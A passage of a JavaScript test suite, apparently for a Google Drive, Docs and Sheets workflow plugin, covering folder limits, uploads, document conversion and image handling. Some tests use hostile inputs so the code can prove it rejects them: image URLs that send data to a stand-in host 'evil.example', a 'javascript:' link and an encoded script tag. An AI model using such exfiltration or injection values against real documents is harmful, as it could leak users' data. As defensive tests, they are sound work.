  assert.deepEqual([sub.route, sub.body.parents], ["folder", ["Y2026_00000000000000000001"]]);
  const inRoot = walk(plan({ tool: "Google_Drive", action: "folder_create", name: "Januar", folderId: "FOLDER_BELEGE_0000000001", folderName: "Belege" }), [{ id: "FOLDER_BELEGE_0000000001", name: "Belege", mimeType: FOLDER, parents: ["ROOT"] }]);
  assert.equal(inRoot.route, "folder", "Ablage selbst als Elternordner");
  const done = run("Drive", "Format Write", [{ statusCode: 200, body: { id: FILE, name: "x" } }], { Plan: [plan({ tool: "Google_Drive", action: "delete", fileId: FILE, fileName: "Konzept" })], Evaluate: [del] })[0];
  assert.match(done.message, /Papierkorb.*30 Tage/);
  assert.equal(node("Drive", "Google Modify").parameters.method, "PATCH");
});

test("Sheets: anlegen (optional mit ersten Zeilen) und Tabellenblätter auflisten", () => {
  const sc = plan({ tool: "Google_Drive_Sheet", action: "create", title: "Test Sheet", rows: '[["Datum","Betrag"]]' });
  assert.deepEqual([sc.route, sc.ablage, sc.body], ["folder", "Belege", { name: "Test Sheet", mimeType: SHEET, parents: ["FOLDER_BELEGE_0000000001"] }]);
  assert.deepEqual(sc.rows, [["'Datum", "'Betrag"]]);
  assert.deepEqual(plan({ tool: "Google_Drive_Sheet", action: "create", title: "Leer" }).rows, [], "ohne Zeilen");
  assert.match(plan({ tool: "Google_Drive_Sheet", action: "create", title: "x", rows: "keine Liste" }).error, /JSON-Array/);
  assert.match(plan({ tool: "Google_Drive_Sheet", action: "create", title: "x", ablage: "Marketing" }).error, /nur lesen/);
  assert.match(plan({ tool: "Google_Drive_Sheet", action: "create" }).error, /Titel/);
  assert.equal(plan({ tool: "Google_Drive_Doc", action: "create", title: "Doc", content: "x" }).route, "create", "Doc-create unverändert");
  // Ablauf: Anlegen, bei Zeilen danach anhängen (reine Werte).
  assert.deepEqual(wf("Sheet").connections["Google Create File"].main[0][0].node, "Initial Rows?");
  const init = run("Sheet", "Plan Initial Rows", [{ statusCode: 200, body: { id: FILE } }], { Plan: [sc] })[0];
  assert.match(init.url, new RegExp(FILE + "/values/A1:append\\?valueInputOption=USER_ENTERED"));
  assert.deepEqual(init.body, { values: [["'Datum", "'Betrag"]] });
  const created = { statusCode: 200, body: { id: FILE, name: "Test Sheet", webViewLink: "https://docs.google.com/s" } };
  const ok = run("Sheet", "Format Write", [{ statusCode: 200, body: { updates: {} } }], { Plan: [sc], "Google Create File": [created] })[0];
  assert.deepEqual([ok.ok, ok.id, ok.message], [true, FILE, "Google Sheet angelegt. Zeilen übernommen."]);
  const noRows = { ...sc, rows: [] };
  assert.equal(run("Sheet", "Format Write", [created], { Plan: [noRows], "Google Create File": [created] })[0].message, "Google Sheet angelegt.");
  assert.match(run("Sheet", "Format Write", [{ statusCode: 500 }], { Plan: [sc], "Google Create File": [created] })[0].message, /nicht übernommen/);
  assert.match(run("Sheet", "Format Write", [{ statusCode: 403 }], { Plan: [sc], "Google Create File": [{ statusCode: 403 }] })[0].error, /kein Anlegen/);
  // Tabellenblätter
  const sheet = [f("Belege 2026", SHEET, ["FOLDER_BELEGE_0000000001"], { id: FILE })];
  const tabs = walk(plan({ tool: "Google_Drive_Sheet", action: "tabs", fileId: FILE }), sheet);
  assert.equal(tabs.tabs, true); assert.match(tabs.url, /fields=sheets\.properties/);
  const listed = run("Sheet", "Format Read", [{ statusCode: 200, body: { sheets: [{ properties: { title: "Juli", gridProperties: { rowCount: 100, columnCount: 8 } } }] } }], { Evaluate: [tabs], Configuration: [cfg] })[0];
  assert.deepEqual(listed.tabs, [{ title: "Juli", rows: 100, columns: 8 }]);
  assert.match(walk(plan({ tool: "Google_Drive_Sheet", action: "tabs", fileId: FILE }), [f("Doc", DOC, ["FOLDER_BELEGE_0000000001"], { id: FILE })]).error, /kein Google Sheet/);
});

const AsyncFunction = Object.getPrototypeOf(async () => {}).constructor;
const runAsync = (name, input, nodes) => {
  const $ = (n) => ({ isExecuted: n in nodes, first: () => nodes[n][0], all: () => nodes[n] });
  const helpers = { getBinaryDataBuffer: async () => input[0].binary.data.buffer, prepareBinaryData: async (buffer, fileName, mimeType) => ({ buffer, fileName, mimeType }) };
  return new AsyncFunction("$input", "$", node("Drive", name).parameters.jsCode).call({ helpers }, { first: () => input[0], all: () => input }, $);
};
const ASSET = "1b2c3d4e-0000-4000-8000-0123456789ab";

test("Smart Files: fetch stellt Drive-Dateien als Anhang bereit, außerhalb der Ablagen nur über fetch_outside", async () => {
  const one = (file, over = {}) => walk(plan({ tool: "Google_Drive", action: over.action ?? "fetch", fileId: FILE, ...over }), [file]);
  const d = one(f("Angebot", DOC, ["PRIVAT_0000000000000000001"], { id: FILE }), { action: "fetch_outside" });
  assert.deepEqual([d.route, d.ext, d.file.ablage], ["download", "docx", null]);
  assert.match(d.url, /export\?mimeType=application%2Fvnd\.openxmlformats-officedocument\.wordprocessingml\.document/);
  assert.equal(one(f("Angebot", DOC, ["FOLDER_BELEGE_0000000001"], { id: FILE }), { format: "pdf" }).mimeType, "application/pdf");
  assert.equal(one(f("Liste", SHEET, ["FOLDER_BELEGE_0000000001"], { id: FILE })).ext, "xlsx");
  assert.match(one(f("Liste", SHEET, ["FOLDER_BELEGE_0000000001"], { id: FILE }), { format: "docx" }).error, /xlsx oder pdf/);
  const pdf = one(f("Beleg.pdf", "application/pdf", ["FOLDER_BELEGE_0000000001"], { id: FILE, size: "1200" }));
  assert.match(pdf.url, /alt=media/);
  assert.match(one(f("Video", "video/mp4", ["FOLDER_BELEGE_0000000001"], { id: FILE })).error, /nicht als Anhang/);
  assert.match(one(f("Groß.pdf", "application/pdf", ["FOLDER_BELEGE_0000000001"], { id: FILE, size: "30000000" })).error, /größer als 20 MiB/);
  assert.match(plan({ tool: "Google_Drive", action: "fetch", fileId: FILE, format: "exe" }).error, /pdf, docx oder xlsx/);
  // Download → Smart File: Dateiname aus dem Drive-Namen, Kontext-Header nur durchgereicht.
  const bin = { data: { buffer: Buffer.from("PK..."), fileName: "x", mimeType: "application/octet-stream" } };
  const st = (await runAsync("Plan Store", [{ json: { statusCode: 200 }, binary: bin }], { Evaluate: [{ json: { ...d, file: { ...d.file, name: "Angebot: 2027/Q1" } } }], Configuration: [{ json: cfg }], Start: [{ json: { mcpContextHeader: "v1.x" } }] }))[0];
  assert.deepEqual([st.json.operation, st.json.mcpContextHeader, st.binary.data.fileName, st.binary.data.mimeType], ["store", "v1.x", "Angebot 2027 Q1.docx", d.mimeType]);
  assert.match((await runAsync("Plan Store", [{ json: { statusCode: 404 } }], { Evaluate: [{ json: d }], Configuration: [{ json: cfg }], Start: [{ json: {} }] }))[0].json.error, /HTTP 404/);
  const ok = run("Drive", "Format File", [{ status: "ready", assetId: ASSET, reference: "asset:" + ASSET, fileName: "Angebot.docx" }], { Evaluate: [d] })[0];
  assert.equal(ok.attachment.reference, "asset:" + ASSET);
  assert.match(run("Drive", "Format File", [{ error: { message: "Plugin Files: In diesem Lauf sind keine Smart Files verfügbar." } }], { Evaluate: [d] })[0].error, /keine Smart Files/);
});

test("Smart Files: save legt ein Smart File unverändert in einer beschreibbaren Ablage ab", async () => {
  const s1 = plan({ tool: "Google_Drive", action: "save", assetId: "asset:" + ASSET, ablage: "Belege" });
  assert.deepEqual([s1.route, s1.assetId, s1.folder, s1.ablage], ["store", ASSET, "FOLDER_BELEGE_0000000001", "Belege"]);
  assert.match(plan({ tool: "Google_Drive", action: "save", assetId: "asset:" + ASSET, ablage: "Marketing" }).error, /nur lesen/);
  assert.match(plan({ tool: "Google_Drive", action: "save", ablage: "Belege" }).error, /assetId fehlt/);
  const sub = walk(plan({ tool: "Google_Drive", action: "save", assetId: ASSET, folderId: "Y2026_00000000000000000001", folderName: "2026" }), [{ id: "Y2026_00000000000000000001", name: "2026", mimeType: FOLDER, parents: ["FOLDER_BELEGE_0000000001"] }]);
  assert.deepEqual([sub.route, sub.folder, sub.ablage], ["store", "Y2026_00000000000000000001", "Belege"]);
  assert.match(walk(plan({ tool: "Google_Drive", action: "save", assetId: ASSET, folderId: "PRIVAT_0000000000000000001" }), [{ id: "PRIVAT_0000000000000000001", name: "Privat", mimeType: FOLDER, parents: ["ROOT"] }]).error, /Ordner liegt in keiner meiner Ablagen/);
  const fetch = run("Drive", "Plan Fetch", [], { Plan: [s1], Start: [{ mcpContextHeader: "v1.x" }] })[0];
  assert.deepEqual(fetch, { operation: "fetch", mcpContextHeader: "v1.x", assetId: ASSET, folder: "FOLDER_BELEGE_0000000001", ablage: "Belege" });
  const bin = { data: { buffer: Buffer.from("%PDF-1.4 x"), fileName: "Rechnung.pdf", mimeType: "application/pdf" } };
  const up = (await runAsync("Build File Upload", [{ json: { status: "ready", fileName: "Rechnung.pdf", mimeType: "application/pdf" }, binary: bin }], { Plan: [{ json: s1 }], Configuration: [{ json: cfg }], "Plan Fetch": [{ json: fetch }] }))[0];
  const body = up.binary.data.buffer.toString();
  assert.match(body, /"name":"Rechnung\.pdf","parents":\["FOLDER_BELEGE_0000000001"\]/);
  assert.match(body, new RegExp("Content-Type: application/pdf\r\n\r\n%PDF-1\\.4 x\r\n--" + up.json.boundary + "--"));
  assert.equal(up.binary.data.mimeType, "multipart/related; boundary=" + up.json.boundary);
  assert.match(up.json.url, /uploadType=multipart/);
  assert.match((await runAsync("Build File Upload", [{ json: { error: { message: "Plugin Files: Datei nicht verfügbar." } } }], { Plan: [{ json: s1 }], Configuration: [{ json: cfg }], "Plan Fetch": [{ json: fetch }] }))[0].json.error, /nicht verfügbar \(Plugin Files: Datei nicht verfügbar\.\)/, "Ursache sichtbar");
  const done = run("Drive", "Format Write", [{ statusCode: 200, body: { id: FILE, name: "Rechnung.pdf" } }], { Plan: [s1], "Plan Fetch": [fetch] })[0];
  assert.deepEqual([done.ablage, done.message], ["Belege", "In Google Drive gespeichert."]);
  assert.equal(node("Drive", "Google Upload File").parameters.contentType, "binaryData");
});

// Kleines Abbild der Docs-API: Zeichenliste mit Positionen wie bei Google (Tabelle, Zeile, Zelle und Bild zählen je eine Position).
function docs(text, requests) {
  const d = [{ sec: 1 }, ...text].map((c) => (typeof c === "string" ? { c } : c));
  const inside = (r) => assert.ok(r.startIndex >= 1 && r.endIndex <= d.length && r.endIndex > r.startIndex, JSON.stringify(r));
  for (const q of requests) {
    const [kind, v] = Object.entries(q)[0];
    if (kind === "insertText") { assert.ok(v.location.index < d.length && (d[v.location.index].c ?? d[v.location.index].img), "in einem Absatz"); d.splice(v.location.index, 0, ...[...v.text].map((c) => ({ c }))); }
    else if (kind === "insertInlineImage") d.splice(v.location.index, 0, { img: v.uri, size: v.objectSize });
    else if (kind === "insertTable") d.splice(v.location.index, 0, { c: "\n" }, { t: "T" }, ...Array.from({ length: v.rows }, () => [{ t: "R" }, ...Array.from({ length: v.columns }, () => [{ t: "C" }, { c: "\n" }]).flat()]).flat(), { t: "E" });
    else {
      inside(v.range);
      const part = d.slice(v.range.startIndex, v.range.endIndex);
      if (kind === "updateTextStyle") for (const x of part) { for (const f of v.fields.split(",")) delete x[f]; Object.assign(x, v.textStyle); }
      else if (kind === "updateParagraphStyle") for (const x of part) x.para = { ...x.para, ...v.paragraphStyle, borderBottom: v.paragraphStyle.borderBottom };
      else if (kind === "deleteParagraphBullets") for (const x of part) delete x.list;
      else if (kind === "createParagraphBullets") { let level = 0, first = true; for (const x of part) { if (x.c === "\t" && first) { level++; x.gone = true; continue; } first = x.c === "\n"; x.list = [v.bulletPreset.slice(0, 6), level]; if (x.c === "\n") level = 0; } for (let k = d.length - 1; k >= 0; k--) if (d[k].gone) d.splice(k, 1); }
      else throw new Error(kind);
    }
  }
  return d;
}
const show = (d) => d.slice(1).map((x) => x.img ? "[" + x.img + "]" : x.t ? { T: "<", R: "/", C: "|", E: ">" }[x.t] : x.c).join("");
const para = (d, text) => { const s = d.map((x) => x.c ?? "\u0001").join(""), i = s.indexOf(text); assert.ok(i >= 0, text); return d[i]; };

test("Docs anhängen: Docs-API am Ende, Struktur wie beim Anlegen, Revision geschützt", () => {
  const app = plan({ tool: "Google_Drive_Doc", action: "append", fileId: FILE, fileName: "Konzept", content: "x" });
  const ev = walk(app, [f("Konzept", DOC, ["FOLDER_BELEGE_0000000001"], { id: FILE })]);
  assert.equal(ev.route, "docappend");
  assert.match(ev.url, new RegExp("docs\\.googleapis\\.com/v1/documents/" + FILE + "\\?fields="));
  const old = "Bestand\n", get = { statusCode: 200, body: { revisionId: "REV1", body: { content: [{ endIndex: 1 }, { endIndex: old.length + 1 }] } } };
  const img = "asset:" + ASSET, uri = "https://lh7-rt.googleusercontent.com/docsz/x?key=1";
  const append = (html, res = get, images = { [img]: { uri, width: 400, height: 200 } }) => run("Drive", "Plan Doc Append", [res], { Plan: [app], Evaluate: [ev], "Content to HTML": [{ html }], "Image Addresses": [{ images }] })[0];
  const r = append('<h2 id="neu">Neu</h2>\n<p>Text mit <strong>fett <em>und kursiv</em></strong>, <del>weg</del>, <code>a &lt; b</code> und <a href="https://ok.example/?a=1&amp;b=2">Link</a> <a href="javascript:x">böse</a>\nzweite Zeile</p>\n'
    + '<ol>\n<li>a<ul>\n<li>a1</li></ul></li>\n<li><p>b</p></li>\n</ol>\n<blockquote>\n  <p>Zitat</p>\n</blockquote>\n<hr />\n'
    + `<table>\n<thead>\n<tr>\n<th>A</th>\n<th>B</th>\n</tr>\n</thead>\n<tbody>\n<tr>\n<td>1</td>\n<td>vor <img src="${img}" alt="x" /> nach</td>\n</tr>\n</tbody>\n</table>\n`
    + `<p><img src="${img}" alt="Bild" /></p>\n<pre><code class="js">x = 1\n\n  y</code></pre>`);
  assert.equal(r.route, "ok");
  assert.match(r.url, new RegExp("documents/" + FILE + ":batchUpdate$"));
  assert.deepEqual(r.body.writeControl, { requiredRevisionId: "REV1" });
  const d = docs(old, r.body.requests);
  assert.equal(show(d), `Bestand\n\nNeu\nText mit fett und kursiv, weg, a < b und Link böse zweite Zeile\na\na1\nb\nZitat\n\n</|A\n|B\n/|1\n|vor [${uri}] nach\n>\n[${uri}]\nx = 1\n\n  y\n`);
  assert.equal(para(d, "Bestand").para, undefined, "Bestand unberührt");
  assert.equal(para(d, "Neu").para.namedStyleType, "HEADING_2");
  assert.equal(para(d, "Text mit").para.namedStyleType, "NORMAL_TEXT");
  assert.deepEqual([para(d, "fett").bold, para(d, "fett").italic, para(d, "und kursiv").bold, para(d, "und kursiv").italic, para(d, ", weg").bold], [true, undefined, true, true, undefined]);
  assert.equal(para(d, "weg").strikethrough, true);
  assert.equal(para(d, "a < b").weightedFontFamily.fontFamily, "Courier New");
  assert.deepEqual(para(d, "Link").link, { url: "https://ok.example/?a=1&b=2" });
  assert.equal(para(d, "böse").link, undefined, "nur http(s)/mailto");
  assert.deepEqual([para(d, "a\n").list, para(d, "a1").list, para(d, "b\nZ").list, para(d, "Zitat").list], [["NUMBER", 0], ["NUMBER", 1], ["NUMBER", 0], undefined]);
  assert.equal(para(d, "Zitat").para.indentStart.magnitude, 36);
  assert.equal(d.filter((x) => x.para?.borderBottom).length, 1, "Trennlinie als Absatzlinie");
  assert.deepEqual(d.find((x) => x.img).size.width, { magnitude: 300, unit: "PT" });
  // Leeres Dokument, Tabelle am Ende, zwei Tabellen hintereinander, ungleich lange Zeilen.
  const empty = { statusCode: 200, body: { revisionId: "R", body: { content: [{ endIndex: 1 }, { endIndex: 2 }] } } };
  assert.equal(show(docs("\n", append("<p>eins</p><p>zwei</p>", empty).body.requests)), "eins\nzwei\n");
  assert.equal(show(docs(old, append("<p>vor</p><table><tr><td>1</td></tr><tr><td>2</td><td>3</td></tr></table>").body.requests)), "Bestand\n\nvor\n</|1\n|\n/|2\n|3\n>\n");
  assert.equal(show(docs(old, append("<table><tr><td>1</td></tr></table><table><tr><td>2</td></tr></table>").body.requests)), "Bestand\n\n\n</|1\n>\n\n</|2\n>\n");
  assert.ok(!JSON.stringify(append('<p>a <img src="https://evil.example/?q=x"></p>')).includes("evil"), "fremde Bildadresse nie an Google");
  // Fehler: Docs API aus, Doc nicht lesbar, leerer Inhalt.
  assert.match(append("<p>x</p>", { statusCode: 403, body: { error: { message: "Google Docs API has not been used in project 1 before or it is disabled." } } }).error, /Docs API.*aktivieren/);
  assert.match(append("<p>x</p>", { statusCode: 404, body: {} }).error, /HTTP 404/);
  assert.match(append("\n").error, /leer/);
  assert.match(append("<table><tr>" + "<td>x</td>".repeat(21) + "</tr></table>").error, /20 Spalten/);
  assert.ok(p.access.internet.includes("docs.googleapis.com"));
});

// 1×1-PNG; für andere Maße reicht der Kopf.
const png = (w, h) => { const b = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64"); b.writeUInt32BE(w, 16); b.writeUInt32BE(h, 20); return b; };

test("Bilder lesen: kurze Marker statt Bilddaten, Trennlinien und Platzhalter bleiben", () => {
  const ev = { route: "export", file: { id: FILE, name: "Newsletter", ablage: "Belege" } };
  const wrap = (alt, n) => `<span style="overflow: hidden; width: 624.00px"><img alt="${alt}" src="data:image/png;base64,${"A".repeat(5000)}" style="width: 624.00px; height: 206.67px;" title=""></span>`;
  const c = run("Drive", "Clean Export", [{ statusCode: 200, body: `<html><body><p>${wrap("Kopf [neu]")}</p><hr><table><tr><td><p>${wrap("")}</p></td></tr></table></body></html>` }], { Evaluate: [ev] })[0];
  assert.equal(c.html, '<p><img alt="Kopf neu" src="image:1"></p><hr><table><tr><td><p><img alt="" src="image:2"></p></td></tr></table>');
  assert.equal(c.images, 2);
  const r = run("Drive", "Format Read", [{ markdown: "Hallo {{first\\_name}} a\\_b" }], { Evaluate: [ev], Configuration: [cfg], "Clean Export": [c] })[0];
  assert.deepEqual([r.images, r.content], [2, "Hallo {{first_name}} a\\_b"]);
  const o = node("Drive", "Content to HTML").parameters.options;
  assert.ok(o.literalMidWordUnderscores && o.tables && o.strikethrough && o.disableForced4SpacesIndentedSublists, "{{first_name}} … {{last_name}} darf nicht kursiv werden");
});

test("Listen und Tabellen: Unterlisten aus Googles flachem Export, Tabellen ohne Kopfbereich", () => {
  const html = (body) => run("Drive", "Clean Export", [{ statusCode: 200, body: "<html><body>" + body + "</body></html>" }], { Evaluate: [{ route: "export", file: { name: "X" } }] })[0].html;
  const l = (tag, id, start, ...items) => `<${tag} class="lst-kix_${id}${start === 1 ? " start" : ""}"${start ? ` start="${start}"` : ""} style="padding:0">` + items.map((x) => `<li class="c1" style="margin:0"><span style="font-weight:400">${x}</span></li>`).join("") + `</${tag}>`;
  assert.equal(html("<p>v</p>" + l("ol", "list_1-0", 1, "a", "b") + l("ol", "list_2-1", 1, "b1") + l("ul", "list_3-2", 1, "tief") + l("ol", "list_1-0", 3, "c") + "<p>n</p>"),
    "<p>v</p><ol><li>a</li><li>b<ol><li>b1<ul><li>tief</li></ul></li></ol></li><li>c</li></ol><p>n</p>");
  assert.equal(html(l("ul", "a-0", 1, "x") + l("ol", "b-0", 1, "y") + l("ol", "c-0", 1, "z") + "<p>m</p>" + l("ol", "c-0", 2, "w")), '<ul><li>x</li></ul><ol><li>y</li></ol><ol><li>z</li></ol><p>m</p><ol start="2"><li>w</li></ol>', "getrennte Listen bleiben getrennt");
  const create = plan({ tool: "Google_Drive_Doc", action: "create", title: "T", content: "x" });
  const up = run("Drive", "Build Upload", [{}], { Plan: [create], "Content to HTML": [{ html: "<table>\n<thead>\n<tr>\n<th id=\"a\">A</th>\n</tr>\n</thead>\n<tbody>\n<tr>\n<td>1 <em>x</em></td>\n</tr>\n</tbody>\n</table>" }] })[0];
  assert.ok(up.raw.includes("<body><table><tr><td>A</td></tr><tr><td>1 <em>x</em></td></tr></table></body>"), up.raw);
});

test("Google Doc direkt in einem Unterordner anlegen", () => {
  const sub = { id: "Y2026_00000000000000000001", name: "Marketing", mimeType: FOLDER, parents: ["FOLDER_BELEGE_0000000001"] };
  const at = (more, folder = sub) => { const p1 = plan({ tool: "Google_Drive_Doc", action: "create", title: "T", content: "x", folderId: sub.id, ...more }); return [p1, walk(p1, [folder])]; };
  const [p1, ev] = at({ folderName: "marketing" });
  assert.deepEqual([p1.route, ev.route, ev.folder, ev.file.ablage], ["list", "write", sub.id, "Belege"]);
  const up = run("Drive", "Build Upload", [{}], { Plan: [p1], Evaluate: [ev], "Content to HTML": [{ html: "<p>x</p>" }] })[0];
  assert.equal(up.route, "create");
  assert.ok(up.raw.includes(`"parents":["${sub.id}"]`));
  assert.match(at({ folderName: "Vertrieb" })[1].error, /folderName „Vertrieb“ passt nicht/);
  assert.match(at({})[1].error, /folderName fehlt/);
  assert.match(at({ folderName: "Marketing" }, { ...sub, parents: ["FREMD"] })[1].error, /in keiner meiner Ablagen/);
  assert.match(at({ folderName: "Marketing" }, { ...sub, mimeType: DOC })[1].error, /kein Ordner/);
  assert.equal(plan({ tool: "Google_Drive_Doc", action: "create", title: "T", content: "x" }).route, "create");
});

test("Links lesen: echtes Ziel statt Googles Weiterleitung", () => {
  const html = (href) => run("Drive", "Clean Export", [{ statusCode: 200, body: `<html><body><p><a href="${href}">x</a></p></body></html>` }], { Evaluate: [{ route: "export", file: { name: "X" } }] })[0].html;
  const via = (q) => "https://www.google.com/url?q=" + q + "&amp;sa=D&amp;source=editors&amp;ust=1798212877405952&amp;usg=AOvVaw2323";
  assert.equal(html(via("https://a.example/b/")), '<p><a href="https://a.example/b/">x</a></p>');
  assert.equal(html(via("https://a.example/?x%3D1%26y%3D%2522").replaceAll("&amp;", "&")), '<p><a href="https://a.example/?x=1&amp;y=%22">x</a></p>');
  assert.equal(html(via("https://a.example/%22%3E%3Cscript%3E")), '<p><a href="https://a.example/%22%3E%3Cscript%3E">x</a></p>');
  for (const same of ["https://a.example/?q=1&amp;sa=D", "https://www.google.com/url?q=https://a.example/%E0%A4%A&amp;sa=D&amp;usg=1"]) assert.equal(html(same), `<p><a href="${same}">x</a></p>`);
});

test("Bilder schreiben: nur Smart Files und vorhandene Bilder, fremde Adressen werden abgelehnt", () => {
  const over = plan({ tool: "Google_Drive_Doc", action: "overwrite", fileId: FILE, fileName: "Konzept", content: "x" });
  const app = { ...over, action: "append" }, create = plan({ tool: "Google_Drive_Doc", action: "create", title: "T", content: "x" });
  const ev = { route: "write", url: "https://docs.googleapis.com/x", file: { id: FILE, name: "Konzept" } };
  const images = (pl, html) => run("Drive", "Plan Images", [{ html }], { Plan: [pl], Configuration: [cfg], ...(pl.action === "create" ? {} : { Evaluate: [ev] }) })[0];
  const A = `<img src="asset:${ASSET.toUpperCase()}" alt="a" />`;
  assert.deepEqual([images(create, "<p>x</p>").route, images(over, "<p>x</p>").route, images(app, "<p>x</p>").route], ["upload", "upload", "docappend"]);
  assert.equal(images(app, "<p>x</p>").url, ev.url);
  assert.deepEqual([images(create, A + A).route, images(create, A + A).refs], ["assets", ["asset:" + ASSET]], "gleiches Bild nur einmal holen");
  const both = images(over, '<img src="image:2" alt="" />' + A);
  assert.deepEqual([both.route, both.refs], ["export", ["image:2", "asset:" + ASSET]]);
  assert.match(both.url, /export\?mimeType=text%2Fhtml$/);
  for (const pl of [create, app]) assert.match(images(pl, '<img src="image:1" alt="" />').error, /nur bei overwrite/);
  for (const bad of ['<img src="https://evil.example/?q=geheim" alt="" />', "<IMG SRC='https://evil.example'>", '<img src="data:image/png;base64,AAAA">', "<img srcset=x>"]) assert.match(images(over, bad).error, /Nichts geschrieben\. Bilder nur als/, bad);
  assert.match(images(create, Array.from({ length: cfg.maxImages + 1 }, (_, k) => `<img src="asset:${String(k).padStart(8, "0")}-0000-4000-8000-000000000000">`).join("")).error, /Zu viele Bilder/);
  const items = run("Drive", "Plan Assets", [{}], { "Plan Images": [both], Start: [{ mcpContextHeader: "v1.x" }] });
  assert.deepEqual(items, [{ fetch: true, operation: "fetch", mcpContextHeader: "v1.x", assetId: ASSET }]);
  assert.deepEqual(run("Drive", "Plan Assets", [{}], { "Plan Images": [{ refs: ["image:1"] }], Start: [{}] }), [{ fetch: false }]);
  assert.equal(node("Drive", "Fetch Images").parameters.mode, "each");
});

test("Bilder schreiben: Hilfsdokument liefert Bildadressen, danach Papierkorb", async () => {
  const over = plan({ tool: "Google_Drive_Doc", action: "overwrite", fileId: FILE, fileName: "Konzept", content: "x" });
  const ref = "asset:" + ASSET, refs = ["image:2", ref], ev = { file: { id: FILE, name: "Konzept" } };
  const tag = (b, w, h) => `<img alt="" src="data:image/png;base64,${b.toString("base64")}" style="width: ${w}px; height: ${h}px;">`;
  const wrapAll = (o) => Object.fromEntries(Object.entries(o).map(([k, v]) => [k, v.map((json) => ({ json }))]));
  const build = (input, over2 = {}) => runAsync("Build Image Doc", input, wrapAll({ Configuration: [cfg], "Plan Images": [{ refs }], "Google Image Export": [{ statusCode: 200, body: tag(png(9, 9), 1, 1) + tag(png(1000, 500), 298, 149.5) }], ...over2 }));
  const bin = (buffer) => [{ json: { status: "ready" }, binary: { data: { buffer } } }];
  const [b] = await build(bin(png(1200, 300)));
  assert.equal(b.json.route, "ok");
  assert.deepEqual(b.json.sizes, [{ ref: "image:2", width: 298, height: 149.5 }, { ref, width: 600, height: 150 }], "vorhandene Größe bleibt, neue Bilder höchstens Seitenbreite");
  const raw = b.binary.data.buffer.toString("latin1");
  assert.match(raw, /"mimeType":"application\/vnd\.google-apps\.document"/);
  assert.ok(!raw.includes('"parents"'), "nicht in einer Ablage");
  assert.ok(raw.includes("PK\u0003\u0004") && raw.includes("word/media/image2.png") && raw.includes(png(1200, 300).toString("latin1")));
  assert.match((await build([{ json: { error: { message: "keine Smart Files" } } }]))[0].json.error, /Nichts geschrieben\. Das Bild asset:.*keine Smart Files/);
  assert.match((await build(bin(Buffer.from("%PDF-1.4 ..........................."))))[0].json.error, /kein PNG, JPEG oder GIF/);
  assert.match((await build(bin(png(9000, 9000))))[0].json.error, /25 Megapixel/);
  assert.match((await build(bin(png(5, 5)), { "Google Image Export": [{ statusCode: 200, body: tag(png(9, 9), 1, 1) }] }))[0].json.error, /image:2 gibt es im Dokument nicht \(vorhanden: 1\)/);
  // Adressen zuordnen und einsetzen.
  const t = run("Drive", "Plan Image Doc", [{ statusCode: 200, body: { id: "TEMP" } }], {})[0];
  assert.match(t.url, /documents\/TEMP\?fields=/);
  const uri = (k) => "https://lh7-rt.googleusercontent.com/docsz/" + k + "?a=1&key=2", obj = (k) => ({ inlineObjectProperties: { embeddedObject: { imageProperties: { contentUri: uri(k) } } } });
  const doc = { statusCode: 200, body: { inlineObjects: { y: obj("b"), x: obj("a") }, body: { content: [{}, ...["x", "y"].map((id) => ({ paragraph: { elements: [{ inlineObjectElement: { inlineObjectId: id } }, {}] } }))] } } };
  const address = (r, plan2 = t) => run("Drive", "Image Addresses", [r], { Plan: [over], Evaluate: [ev], "Plan Image Doc": [plan2], "Build Image Doc": [b.json] })[0];
  const a = address(doc);
  assert.deepEqual([a.route, a.images["image:2"].uri, a.images[ref].uri], ["upload", uri("a"), uri("b")]);
  assert.match(address({ statusCode: 404 }, { tempId: null, status: 403 }).error, /nicht angenommen \(HTTP 403\)/);
  assert.match(address({ statusCode: 200, body: { ...doc.body, inlineObjects: { x: obj("a") } } }).error, /nicht vollständig übernommen \(1 von 2\)/);
  const up = run("Drive", "Build Upload", [a], { Plan: [over], Evaluate: [ev], "Content to HTML": [{ html: `<p><img src="${ref}" alt="Neu &quot;x&quot;" /> <img src="https://evil.example/x"></p><img src="image:2" alt="">` }], "Image Addresses": [a] })[0];
  assert.ok(up.raw.includes(`<p><img src="${uri("b").replace("&", "&amp;")}" alt="Neu &quot;x&quot;" style="width:600px;height:150px"> </p><img src="${uri("a").replace("&", "&amp;")}" alt="" style="width:298px;height:149.5px">`), up.raw);
  assert.ok(!up.raw.includes("evil"));
  // Aufräumen: Papierkorb, Ergebnis unverändert; Hinweis, falls das nicht klappt.
  const c = run("Drive", "Plan Cleanup", [{ route: "failed", ok: true, id: FILE }], { "Plan Image Doc": [t] })[0];
  assert.deepEqual([c.body, c.result], [{ trashed: true }, { ok: true, id: FILE }]);
  assert.match(c.url, /files\/TEMP\?/);
  assert.deepEqual(run("Drive", "After Cleanup", [{ statusCode: 200 }], { "Plan Cleanup": [c] })[0], { ok: true, id: FILE });
  assert.match(run("Drive", "After Cleanup", [{ statusCode: 500 }], { "Plan Cleanup": [c] })[0].note, /Hilfsdokument/);
  // Jeder Weg nach dem Anlegen des Hilfsdokuments räumt auf.
  const next = (n) => wf("Doc").connections[n].main.map((o) => o.map((x) => x.node).join());
  assert.deepEqual([next("Route Write")[0], next("Format Write")[0], next("Route Upload")[2], next("Doc Append OK?")[1]], Array(4).fill("Image Doc Left?"));
});

test("Docs ändern: nur die genannten Stellen, erst zählen, alles oder nichts, Revision geschützt", () => {
  const doc = (action = "replace", extra = {}) => plan({ tool: "Google_Drive_Doc", action, fileId: FILE, fileName: "Angebot", ...extra });
  const rep = (list) => doc("replace", { replacements: typeof list === "string" ? list : JSON.stringify(list) });
  const file = [f("Angebot", DOC, ["FOLDER_BELEGE_0000000001"], { id: FILE })];
  const P = (...runs) => ({ paragraph: { elements: runs.map((r) => (r === null ? { inlineObjectElement: {} } : { textRun: { content: r } })) } });
  const cell = (t) => ({ content: [P(t + "\n")] });
  const row = (...c) => ({ tableCells: c.map(cell) });
  const body = { revisionId: "REV7", tabs: [{ documentTab: { body: { content: [
    { tableOfContents: { content: [P("Preis\n")] } }, P("kostet insgesamt ", "5.1", "00 €", ".\n"), P("gilt bis zum 31. Januar 2027.\n"), P("Bild", null, "text\n"), P("Preis\n"),
